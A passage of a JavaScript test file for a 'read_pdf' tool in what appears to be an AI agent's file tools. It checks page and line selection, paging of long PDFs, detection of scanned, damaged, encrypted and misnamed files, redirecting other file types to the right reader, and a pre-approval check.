  const p = put("three.pdf", PDFM.build(PDFM.simple([pdfPage("one"), pdfPage("two"), pdfPage("three")])));
  let r = await rd("read_pdf", { path: p, pages: "2" });
  assert.equal(r.ok, true, r.text);
  assert.ok(r.text.includes("1: ## Page 2\n2: two"), r.text);
  assert.ok(!/: one\b/.test(r.text) && !/: three\b/.test(r.text));
  assert.match(r.text, /\[The pages asked for, 2 lines\.\]$/);
  assert.equal(r.summary, "Read three.pdf, pages 2");
  r = await rd("read_pdf", { path: p, pages: "2-3" });
  assert.ok(r.text.includes(": two") && r.text.includes(": three") && !r.text.includes(": one"), r.text);
  r = await rd("read_pdf", { path: p, pages: [1, 3] });
  assert.ok(r.text.includes("1: ## Page 1\n2: one\n3: ## Page 3\n4: three"), r.text);
  r = await rd("read_pdf", { path: p, page: 3 });
  assert.ok(r.text.includes("1: ## Page 3"), r.text);
  r = await rd("read_pdf", { path: p, page_range: "1-" });
  assert.ok(r.text.includes(": three"), r.text);
  r = await rd("read_pdf", { path: p, pages: "2", start_line: 2, end_line: 2 });
  assert.ok(r.text.includes("\n2: two\n") && !r.text.includes("1: ## Page"), r.text);
});

test("read_pdf pages that are wrong say what is wrong and how many pages there are", T, async () => {
  const p = put("two.pdf", PDFM.build(PDFM.simple([pdfPage("a"), pdfPage("b")])));
  let r = await rd("read_pdf", { path: p, pages: "9" });
  assert.equal(r.ok, false);
  assert.match(r.text, /The PDF has 2 pages; there is no page 9/);
  r = await rd("read_pdf", { path: p, pages: "three" });
  assert.match(r.text, /pages should look like 3, 3-5 or 2,4-6/);
  r = await rd("read_pdf", { path: p, pages: "5-2" });
  assert.match(r.text, /goes upward/);
  r = await rd("read_pdf", { path: p, start_line: 99 });
  assert.match(r.text, /start_line 99 is past the end: the text has 4 lines/);
  r = await rd("read_pdf", { path: p, start_line: 4, end_line: 2 });
  assert.match(r.text, /end_line \(2\) is before start_line \(4\)/);
});

test("read_pdf of a long document comes in parts, and the tail says how to go on (with the same pages)", T, async () => {
  const many = (n) => "BT /F1 10 Tf 72 700 Td " + Array.from({ length: n }, (_, i) => (i ? "0 -12 Td " : "") + "(line " + (i + 1) + ") Tj").join(" ") + " ET";
  const p = put("long.pdf", PDFM.build(PDFM.simple([many(700), many(5)]), "/Root 1 0 R"));
  let r = await rd("read_pdf", { path: p });
  assert.equal(r.ok, true, r.text);
  const first = rowNumbers(r.text);
  assert.equal(first.length, ft.LIMITS.readLines);
  assert.match(r.text, new RegExp("\\[Lines 1-" + ft.LIMITS.readLines + " of 707\\. More follows: call read_pdf with start_line=" + (ft.LIMITS.readLines + 1) + "\\.\\]$"));
  r = await rd("read_pdf", { path: p, start_line: ft.LIMITS.readLines + 1 });
  assert.match(r.text, /\[Lines 501-707 of 707\.\]$/);
  assert.equal(r.summary, "Read long.pdf, lines 501-707");
  r = await rd("read_pdf", { path: p, pages: "1-2" });
  assert.match(r.text, /More follows: call read_pdf with start_line=501 \(and the same pages\)\.\]$/);
});

test("read_pdf of a scan says there is no text; of a page with no text, the page says it", T, async () => {
  const scan = put("scan.pdf", PDFM.build(PDFM.simple(["q 100 0 0 100 0 0 cm /Im0 Do Q", "q Q"])));
  let r = await rd("read_pdf", { path: scan });
  assert.equal(r.ok, true, r.text);
  assert.ok(r.text.includes("[No text on this page"), r.text);
  assert.match(r.text, /No page read has any text: this PDF is probably scanned/);
  const mixed = put("mixed.pdf", PDFM.build(PDFM.simple([pdfPage("has text"), "q Q"])));
  r = await rd("read_pdf", { path: mixed });
  assert.doesNotMatch(r.text, /probably scanned/);
});

test("read_pdf refuses what is not a readable PDF, in words that say what to use or do", T, async () => {
  const pdfFile = put("a.pdf", PDFM.build(PDFM.simple([pdfPage("x")])));
  const docx = put("a.docx", "x");
  const xlsx2 = fixtureCopy("office-sample.xlsx");
  const pp = fixtureCopy("office-sample.pptx");
  let r = await rd("read_pdf", { path: xlsx2 });
  assert.match(r.text, /Use read_xlsx/);
  r = await rd("read_pdf", { path: pp });
  assert.match(r.text, /Use read_pptx/);
  r = await rd("read_pdf", { path: docx });
  assert.match(r.text, /Use read_docx/);
  r = await rd("read_pdf", { path: put("notes.txt", "hello") });
  assert.match(r.text, /reads \.pdf files only/);
  r = await rd("read_xlsx", { path: pdfFile });
  assert.match(r.text, /Use read_pdf/);
  r = await rd("read_pptx", { path: pdfFile });
  assert.match(r.text, /Use read_pdf/);
  r = await rd("read_file", { path: pdfFile });
  assert.match(r.text, /Use read_pdf to read its text/);
  assert.match(r.text, /\.zotero-ft-cache/);
  r = await rd("read_pdf", { path: path.dirname(pdfFile) });
  assert.match(r.text, /is a folder/);
  r = await rd("read_pdf", { path: put("fake.pdf", "this is a text file named .pdf") });
  assert.equal(r.ok, false);
  assert.match(r.text, /does not look like a PDF/);
  r = await rd("read_pdf", { path: put("cut.pdf", "%PDF-1.4\nnothing else\n") });
  assert.match(r.text, /damaged: its page list cannot be found/);
  const enc = PDFM.makeEnc("aes-128", { wrongPassword: true });
  const objs = PDFM.simple([pdfPage("secret")], { enc });
  objs[21] = enc.dict;
  r = await rd("read_pdf", { path: put("locked.pdf", PDFM.build(objs, "/Root 1 0 R /Encrypt 21 0 R " + enc.idStr)) });
  assert.equal(r.ok, false);
  assert.match(r.text, /needs a password to open/);
  r = await rd("read_pdf", { path: path.join(outside, "x.pdf") });
  assert.equal(r.ok, false);
});

test("read_pdf is checked before the approval card: the card shows the pages and lines, and a call that cannot work is refused", T, async () => {
  const p = put("card.pdf", PDFM.build(PDFM.simple([pdfPage("x"), pdfPage("y")])));
  let c = await ft.checkTool("read_pdf", { path: p, pages: "2-3" }, readOpts());
  assert.equal(c.ok, true, c.text);
  assert.equal(c.card.tool, "read_pdf");
  assert.equal(c.card.path, p);
  assert.equal(c.card.pages, "2-3");
  c = await ft.checkTool("read_pdf", { path: p, start_line: 3, end_line: 9 }, readOpts());
  assert.deepEqual([c.card.start, c.card.end, c.card.pages], [3, 9, undefined]);
  c = await ft.checkTool("read_pdf", { path: p, pages: [1, 2] }, readOpts());
  assert.equal(c.card.pages, "1,2");
  for (const [args, re] of [
    [{ path: p, pages: "x" }, /pages should look like/],
    [{ path: p, pages: "0" }, /first page is 1/],
    [{ path: put("t2.txt", "x") }, /reads \.pdf files only/],
    [{ path: fixtureCopy("office-sample.xlsx") }, /Use read_xlsx/],
    [{ path: path.dirname(p) }, /is a folder/],
    [{}, /A path is needed/],
  ]) {
    c = await ft.checkTool("read_pdf", args, readOpts());
    assert.equal(c.ok, false, JSON.stringify(args));
    assert.match(c.text, re);
  }
});
